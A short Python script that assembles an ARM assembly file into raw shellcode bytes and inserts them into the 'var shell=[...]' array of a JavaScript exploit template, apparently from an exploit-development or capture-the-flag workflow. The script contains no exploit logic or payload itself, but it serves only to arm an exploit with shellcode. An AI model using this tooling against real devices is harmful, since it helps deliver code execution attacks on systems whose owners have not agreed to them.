import subprocess, sys, re, os
asm=sys.argv[1]
outjs=sys.argv[2]
base=sys.argv[3] if len(sys.argv)>3 else '/tmp/exploit_pidtid.js'
# assemble
subprocess.run(['arm-linux-gnueabihf-as','-o','/tmp/sh.o',asm],check=True)
subprocess.run(['arm-linux-gnueabihf-ld','-Ttext=0','-o','/tmp/sh.elf','/tmp/sh.o'],check=True)
subprocess.run(['arm-linux-gnueabihf-objcopy','-O','binary','/tmp/sh.elf','/tmp/sh.bin'],check=True)
b=open('/tmp/sh.bin','rb').read()
print('shell bytes',len(b),list(b))
js=open(base).read()
arr='var shell=['+','.join(str(x) for x in b)+'];'
js2=re.sub(r'var shell=\[[^]]*\];',arr,js,count=1)
assert js2!=js or arr in js
open(outjs,'w').write(js2)
